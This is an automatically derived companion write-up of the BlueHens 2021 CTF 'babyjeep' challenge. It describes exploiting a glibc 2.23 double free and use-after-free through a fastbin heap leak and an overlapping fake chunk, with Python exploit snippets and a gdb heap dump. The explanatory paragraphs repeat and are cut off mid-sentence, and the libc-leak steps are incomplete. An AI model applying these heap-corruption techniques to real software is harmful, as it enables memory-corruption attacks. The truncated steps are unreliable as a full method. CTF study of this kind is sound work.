# Babyjeep: BlueHensCTF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E599EC565B9632DA`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/CTFs/BlueHens2021/babyjeep/README.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/BlueHens2021/babyjeep/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Collection
**Difficulty:** 

## Description

The file and checksec output are as given below:-

## Concept

As you can see that the obj.chungus is not being checked for itself being already free or this pointer is not being updated once free(chungus[idx]) is called. The vulnerability was in this binary was of the double free and the given libc was GLIBC 2.23, so from that we know it could be considered to be just double free. Also, the show function had UAF as well, allowing us to leak addresses. Constraints The reasonable constraint we had here is size check for the allocation which was only limited for the fastbin size apparently, even less being 111.

## Objective

Reproduce the documented solution for Babyjeep: BlueHensCTF and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Heap Leak
- Heap Leak (command 2)
- LIBC Leak
- LIBC Leak (command 2)

## Tools

python, gdb, checksec, file, foremost

## Phases

### analysis: Heap Leak

This is the foremost thing to do, meaning that we have to have a heap leak to carry out the whole exploit. So, to do so, we will just perform double free from the delete function and use the UAF in the show to leak the heap address, since fd of the chunk woule be populated as multiple chunks from the same size would be free. the linked list would be populated, hence giving us address of a chunk.

```py
malloc(0,0x40,b"A")  # chungus[0]
malloc(1,0x40,b"B")  # chungus[1]
malloc(2,0x40,b"C")  # chungus[2]
malloc(3,0x40,b"D")  # chungus[3]
malloc(4,0x40,b"E")  # chungus[4]

free(0)
free(1)
free(0)
```

**Expected:** show to leak the heap address, since fd of the chunk woule be populated as multiple chunks from the same size would be free.

### analysis: Heap Leak (command 2)

This is the foremost thing to do, meaning that we have to have a heap leak to carry out the whole exploit. So, to do so, we will just perform double free from the delete function and use the UAF in the show to leak the heap address, since fd of the chunk woule be populated as multiple chunks from the same size would be free. the linked list would be populated, hence giving us address of a chunk.

```py
heap_leak = show(0)[1:7]
heap_leak = u64(heap_leak+b"\x00\x00")
log.info(f"HEAP:  {hex(heap_leak)}")
```

**Expected:** show to leak the heap address, since fd of the chunk woule be populated as multiple chunks from the same size would be free.

### analysis: LIBC Leak

Now, we have the heap leak, so we could craft an overlapping chunk such that creating a fake chunk making it look like a chunk that will belong to the smallbin once free'd. This sounds a bit intimidating but it is not, if you figure out the pattern. I'll try my best to simplify:- We will first, reuqest for chunk[0], this will give us the ability to overwrite the fd of the chunk[0] such that the it will be returned in th next allocation request from the same bin. Let's see for now:- We will get t

```py
malloc(0,0x40,p64(heap_leak-0x10)+p64(0x0)*6+p64(0x51))
```

**Expected:** returned in th next allocation request from the same bin.

### analysis: LIBC Leak (command 2)

Now, we have the heap leak, so we could craft an overlapping chunk such that creating a fake chunk making it look like a chunk that will belong to the smallbin once free'd. This sounds a bit intimidating but it is not, if you figure out the pattern. I'll try my best to simplify:- We will first, reuqest for chunk[0], this will give us the ability to overwrite the fd of the chunk[0] such that the it will be returned in th next allocation request from the same bin. Let's see for now:- We will get t

Documented artifact:
gef➤  x/40xg 0x55a76febb060 - 0x60
0x55a76febb000:	0x0000000000000000	0x0000000000000051  <--  chunk[0]
0x55a76febb010:	0x000055a76febb040	0x0000000000000000
0x55a76febb020:	0x0000000000000000	0x0000000000000000
0x55a76febb030:	0x0000000000000000	0x0000000000000000
0x55a76febb040:	0x0000000000000000	0x0000000000000051  <--  fake_chunk
0x55a76febb050:	0x0000000000000000	0x0000000000000051  <--  chunk[1]
0x55a76febb060:	0x000055a76febb000	0x0000000000000000
0x55a76febb070:	0x0000000000000000	0x0000000000000000

**Expected:** returned in th next allocation request from the same bin.

### analysis: LIBC Leak (command 3)

Now, we have the heap leak, so we could craft an overlapping chunk such that creating a fake chunk making it look like a chunk that will belong to the smallbin once free'd. This sounds a bit intimidating but it is not, if you figure out the pattern. I'll try my best to simplify:- We will first, reuqest for chunk[0], this will give us the ability to overwrite the fd of the chunk[0] such that the it will be returned in th next allocation request from the same bin. Let's see for now:- We will get t

```py
malloc(1,0x40,b"A")
malloc(5,0x40,b"B")
```

**Expected:** returned in th next allocation request from the same bin.

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/CTFs/BlueHens2021/babyjeep/README.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/BlueHens2021/babyjeep/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
